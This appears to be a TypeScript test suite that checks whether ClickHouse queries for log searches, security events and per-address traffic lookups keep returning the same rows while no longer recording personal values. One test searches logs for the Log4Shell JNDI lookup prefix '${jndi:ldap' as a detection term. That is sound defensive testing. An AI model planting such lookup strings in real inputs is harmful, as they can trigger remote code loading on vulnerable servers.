            buildTextMatchesValue(
              new Statement(["principalUser"], []),
              "Alice",
              {
                isAddressRange: false,
              },
            ),
          );

          return statement;
        },
        values: ["alice"],
        findsRows: true,
      },
      {
        name: "an explorer search for a lookup string",
        issue: "#11622",
        statement: (): Statement => {
          return logRead(
            logWhere({ projectId: PROJECT, body: new Search("${jndi:ldap") }),
          );
        },
        values: ["${jndi:"],
        findsRows: true,
        scanWords: true,
      },
      {
        name: "a security events filter on the metadata address, among the observables",
        issue: "#11622",
        statement: (): Statement => {
          const statement: Statement = SQL`SELECT eventUid FROM `;

          statement.append(`${database}.${TABLES["event"]!}`);
          statement.append(" WHERE TRUE ");
          statement.append(
            new StatementGenerator<SecurityEvent>({
              modelType: SecurityEvent,
              database: clickhouse,
            }).toWhereStatement({
              projectId: PROJECT,
              observables: new Includes([METADATA_ADDRESS]),
            } as never),
          );

          return statement;
        },
        values: [METADATA_ADDRESS],
        findsRows: true,
        scanWords: true,
      },
      {
        name: "a case's address: the requests that reached the app",
        issue: "#11623",
        statement: (): Statement => {
          return buildReachedRequestsStatement({
            projectId: PROJECT,
            addresses: [ADDRESS],
            start: SINCE,
            end: UNTIL,
            serviceFilter: {},
            limit: 10,
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "a case's address: what the edge did with it",
        issue: "#11623",
        statement: (): Statement => {
          return buildEdgeActivityStatement({
            projectId: PROJECT,
            addresses: [ADDRESS],
            start: SINCE,
            end: UNTIL,
            serviceFilter: {},
            limit: 10,
          });
        },
        values: [ADDRESS],
        findsRows: false,
      },
      {
        name: "a case's address: the users who signed in from it",
        issue: "#11623",
        statement: (): Statement => {
          return buildSignedInUsersStatement({
            projectId: PROJECT,
            address: ADDRESS,
            start: SINCE,
            end: UNTIL,
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "a case's address: the networks its events named",
        issue: "#11623",
        statement: (): Statement => {
          return buildAddressAsnsStatement({
            projectId: PROJECT,
            spellings: [ADDRESS, `::ffff:${ADDRESS}`],
            since: SINCE,
            until: UNTIL,
          });
        },
        values: [ADDRESS],
        findsRows: false,
      },
      {
        name: "a case's address: the app's server spans from it",
        issue: "#11623",
        statement: (): Statement => {
          return buildSpanRequestsStatement({
            projectId: PROJECT,
            address: ADDRESS,
            start: SINCE,
            end: UNTIL,
            since: null,
            recentSince: SINCE,
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "a case's address: the app's access log lines from it",
        issue: "#11623",
        statement: (): Statement => {
          return buildLogRequestsStatement({
            projectId: PROJECT,
            address: ADDRESS,
            start: SINCE,
            end: UNTIL,
            since: null,
            recentSince: SINCE,
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "a case's address: the app's access log lines from it, over stretches of the window",
        issue: "#11623",
        statement: (): Statement => {
          const middle: Date = new Date(
            (SINCE.getTime() + UNTIL.getTime()) / 2,
          );

          return buildLogRequestsStatement({
            projectId: PROJECT,
            address: ADDRESS,
            start: SINCE,
            end: UNTIL,
            since: null,
            recentSince: SINCE,
            ranges: [
              { start: SINCE, end: middle, isEndIncluded: false },
              { start: middle, end: UNTIL, isEndIncluded: true },
            ],
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "a case's address: the app's server spans from it, by the quarter hour",
        issue: "#11623",
        statement: (): Statement => {
          return buildRequestBucketsStatement({
            source: AddressRequestsSource.Spans,
            projectId: PROJECT,
            address: ADDRESS,
            start: SINCE,
            end: UNTIL,
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "a case's address: the app's access log lines from it, by the quarter hour",
        issue: "#11623",
        statement: (): Statement => {
          return buildRequestBucketsStatement({
            source: AddressRequestsSource.Logs,
            projectId: PROJECT,
            address: ADDRESS,
            start: SINCE,
            end: UNTIL,
          });
        },
        values: [ADDRESS],
        findsRows: true,
      },
      {
        name: "the flow scan: the traffic of the addresses a feed knows",
        issue: "#11623",
        statement: (): Statement => {
          return buildFlowsOfAddressesStatement({
            projectId: PROJECT,
            arrivedAfter: SINCE,
            arrivedUntil: UNTIL,
            happenedAfter: SINCE,
            addresses: [ADDRESS, "192.0.2.99"],
            limit: 100,
          });
        },
        values: [ADDRESS, "192.0.2.99"],
        findsRows: true,
      },
      {
        name: "Network Traffic: the traffic of the addresses a name was found for",
        issue: "#11623",
        statement: (): Statement => {
          return NetworkTrafficAggregationService.buildAddressTrafficStatement(
            {
              projectId: PROJECT,
              startTime: SINCE,
              endTime: UNTIL,
              devices: {},
              filters: {},
            },
            [ADDRESS],
          );
        },
        values: [ADDRESS],
        findsRows: true,
      },
    ];

    describe.each([
      ["the new analyzer", { enable_analyzer: 1 }],
      ["the old analyzer", { enable_analyzer: 0 }],
    ])("with %s", (_name: string, settings: JSONObject) => {
      test.each(
        READS.map((read: Read): [string, Read] => {
          return [`${read.issue} ${read.name}`, read];
        }),
      )(
        "%s: the same rows as before; nothing of it written down now, where before it was",
        async (_title: string, read: Read) => {
          await examine(read, settings);
        },
      );
    });
  },
);

describe("Personal values ClickHouse suite wiring", () => {
  test("runs whenever the suite is under CI", () => {
    if (process.env["GITHUB_ACTIONS"] === "true") {
      expect(endpoint).toBeTruthy();
    }
  });
});
